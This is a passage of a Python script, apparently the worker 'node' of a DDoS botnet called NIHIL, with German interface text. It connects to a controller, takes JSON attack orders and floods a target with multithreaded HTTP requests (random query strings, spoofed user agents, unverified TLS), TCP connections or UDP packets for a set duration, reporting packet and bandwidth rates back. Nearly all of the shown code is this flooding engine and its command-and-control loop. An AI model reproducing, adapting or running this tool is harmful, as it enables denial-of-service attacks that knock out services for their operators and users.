⠀⠀⠀⠀⠀⠀⠀⠈⠛⠛⣿⣽⣭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣳⣶⣦⣤⡤⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣮⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⣐⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣛⣛⣟⣻⣯⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣻⣹⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢀⣀⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣏⣛⡂⠀⢸⡶⡿⣟⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⢶⣓⣻⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣾⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠩⢭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣶⡦⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣻⣿⣿⡿⢿⣿⠀⠀⠀⠀⠙⠳⣶⣶⣶⣾⣿⣿⣿⣿⡿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⡄⠐⢄⣨⠉⠛⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠖⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣹⣿⣿⣿⣷⣾⣿⠀⠀⠀⠀⠀⠀⠉⠙⠛⠛⠟⠛⠛⠉⠁⠀⠀⡀⠐⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠳⠼⣆⠈⢃⣠⣄⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠋⢉⣡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⢿⣿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣀⠀⠀⠀⠀⠀⠀⣀⣀⣲⣤⣤⡠⠤⠤⡤⠮⠄⠐⠢⠤⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⢆⡾⢱⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠛⠉⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⠯⠅⠓⠒⠓⢢⠖⣣⢞⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣯⢿⣿⣿⣿⣷⣤⣀⣤⣤⣯⣬⣭⣿⣿⣿⣾⣯⣿⣿⣿⣲⣘⡒⣤⡀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣀⣭⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⢿⠃⣠⣾⣿⣿⣿⣿⣿⠭⠛⠛⢿⠇⠀⠀⠀⠀⠀⠀⠉⠀⡉⠭⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⣿⣿⣿⣿⣿⠿⠓⠰⠔⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⢀⡩⠽⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣿⣿⣿⣿⣟⢲⣖⠒⢤⠄⢠⠀⢠⢤⠀⡄⢀⡀⠐⡑⢉⣋⡙⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣿⣧⣤⣖⡤⠤⠒⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠭⣵⠾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣭⡙⠯⠀⠮⠤⠎⡀⠯⠁⠸⠁⠼⠀⠜⢇⣨⣷⣛⣻⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⡷⡶⠯⠏⠉⠑⣢⠤⠆⠀⠀
⠀⠀⠀⠀⠐⠒⠚⠙⢉⣯⣭⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡾⣵⣲⠯⠁⡆⡠⠃⡴⠀⠀⢠⠞⣆⠴⠒⡰⠀⠚⣭⣛⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣽⣿⠷⠒⠢⠬⣉⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠴⠶⠾⠾⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣽⡿⣽⣽⢾⡿⢧⠭⠤⠤⠭⠤⠤⠭⠩⠈⠉⠁⠓⠂⠉⠻⠟⠻⠛⠿⠿⠿⠿⠿⠿⠿⠿⢿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣟⣛⠉⠭⠽⠭⢭⣥⠤⡤⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠀⠀⠀⠀⠉⠉⠋⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠛⠛⠉⠀⠈⠉⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""

NIHIL = r"""
.S_sSSs     .S   .S    S.    .S  S.
.SS~YS%%b   .SS  .SS    SS.  .SS  SS.
S%S   `S%b  S%S  S%S    S%S  S%S  S%S
S%S    S%S  S%S  S%S    S%S  S%S  S%S
S%S    S&S  S&S  S%S SSSS%S  S&S  S&S
S&S    S&S  S&S  S&S  SSS&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S*S    S*S  S*S  S*S    S*S  S*S  S*b
S*S    S*S  S*S  S*S    S*S  S*S  S*S.
S*S    S*S  S*S  S*S    S*S  S*S   SSSbs
S*S    SSS  S*S  SSS    S*S  S*S    YSSP
SP          SP          SP   SP
Y           Y           Y    Y
"""


def glow(text, col=W):
    print(DIM + " " + text + RST)
    print("\033[1A\r" + B + col + text + RST, flush=True)


def beam():
    glow("━" * min(shutil.get_terminal_size((70, 40)).columns - 2, 118))


def log(tag, msg, col=WD):
    print(f"{GR}{time.strftime('%H:%M:%S')}{RST} {DIM}│{RST} {R}{tag:<10}{RST} {col}{msg}{RST}", flush=True)


def screen(title, sub=""):
    os.system("clear")
    cols = shutil.get_terminal_size((70, 40)).columns
    if cols >= 110:
        print(R + BANNER + RST)
        print()
    for l in NIHIL.splitlines():
        glow(l)
    print()
    beam()
    print(f"{R}{B}▌{RST} {W}{B}{title.upper()}{RST}  {GR}{sub}{RST}")
    beam()
    print()


class Engine:
    def __init__(self, cfg, emit):
        self.cfg = cfg
        self.emit = emit
        self.stop_ev = threading.Event()
        self.lock = threading.Lock()
        self.hits = 0
        self.byts = 0
        self.host = cfg["host"]
        self.ip = cfg["ip"]
        self.port = int(cfg["port"])
        self.path = cfg.get("path") or "/"
        self.mode = cfg.get("mode", "http")
        self.tls = bool(cfg.get("tls"))
        self.ctx = ssl._create_unverified_context() if self.tls else None
        self.pay = os.urandom(1024)

    def _add(self, h, b):
        with self.lock:
            self.hits += h
            self.byts += b

    def _http(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                if self.tls:
                    s = self.ctx.wrap_socket(s, server_hostname=self.host)
                req = (f"GET {self.path}{'&' if '?' in self.path else '?'}{random.randint(0, 99999999)} HTTP/1.1\r\n"
                       f"Host: {self.host}\r\nUser-Agent: {random.choice(UA)}\r\n"
                       "Accept: */*\r\nAccept-Encoding: gzip, deflate\r\n"
                       "Cache-Control: no-cache\r\nConnection: close\r\n\r\n")
                s.sendall(req.encode())
                try:
                    s.recv(2048)
                except Exception:
                    pass
                self._add(1, len(req))
                s.close()
            except Exception:
                self._add(1, 0)

    def _tcp(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                s.sendall(self.pay)
                self._add(1, len(self.pay))
                s.close()
            except Exception:
                self._add(1, 0)

    def _udp(self):
        while not self.stop_ev.is_set():
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.settimeout(2)
                s.sendto(self.pay, (self.ip, self.port))
                self._add(1, len(self.pay))
                s.close()
            except Exception:
                self._add(1, 0)

    def _reporter(self):
        lh = lb = 0
        while not self.stop_ev.is_set():
            time.sleep(1)
            with self.lock:
                h, b = self.hits, self.byts
            self.emit({"t": "stats", "pps": h - lh, "bw": b - lb})
            lh, lb = h, b

    def _watchdog(self):
        time.sleep(int(self.cfg.get("duration", 60)))
        self.stop()

    def start(self):
        fn = {"http": self._http, "tcp": self._tcp, "udp": self._udp}.get(self.mode, self._http)
        for _ in range(int(self.cfg.get("threads", 64))):
            threading.Thread(target=fn, daemon=True).start()
        threading.Thread(target=self._reporter, daemon=True).start()
        if self.cfg.get("duration"):
            threading.Thread(target=self._watchdog, daemon=True).start()

    def stop(self):
        if self.stop_ev.is_set():
            return
        self.stop_ev.set()
        with self.lock:
            log("done", f"{self.hits} hits · {self.byts/1048576:.1f} MB", W)


async def main():
    host = sys.argv[1] if len(sys.argv) > 1 else input("controller ip › ").strip()
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 5555

    screen("node", "verbinde …")
    while True:
        try:
            reader, writer = await asyncio.open_connection(host, port)
            break
        except OSError as e:
            print(f" {RD}{e}{RST}  {GR}retry …{RST}")
            await asyncio.sleep(2)

    loop = asyncio.get_running_loop()
    q = asyncio.Queue()

    def emit(obj):
        loop.call_soon_threadsafe(q.put_nowait, obj)

    async def sender():
        while True:
            obj = await q.get()
            try:
                writer.write((json.dumps(obj) + "\n").encode())
                await writer.drain()
            except Exception:
                return

    st = asyncio.create_task(sender())
    engine = None

    screen("node", f"verbunden mit {host}:{port}")
    emit({"t": "hello"})
    log("node", "bereit — warte auf befehl", W)

    try:
        while True:
            raw = await reader.readline()
            if not raw:
                log("node", "controller getrennt", RD)
                break
            m = json.loads(raw)
            if m["t"] == "attack":
                screen("angriff", f"{m['mode']} → {m['ip']}:{m['port']}")
                beam()
                print(f" {R}target{RST}  {W}{m['ip']}:{m['port']}{RST}  {DIM}·{RST} {W}{m['mode']}{RST}")
                print(f" {R}threads{RST} {W}{m['threads']}{RST}  {DIM}·{RST} {W}{m['duration']}s{RST}")
                beam()
                print()
                log("node", f"feuer auf {m['ip']}:{m['port']} ({m['mode']})", W)
                engine = Engine(m, emit)
                engine.start()
            elif m["t"] == "stop" and engine:
                engine.stop()
                engine = None
    except KeyboardInterrupt:
        pass
    finally:
        if engine:
            engine.stop()
        st.cancel()
        try:
            writer.close()
        except Exception:
            pass


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        os.system("clear")
        print(R + "  nihil · beendet" + RST)
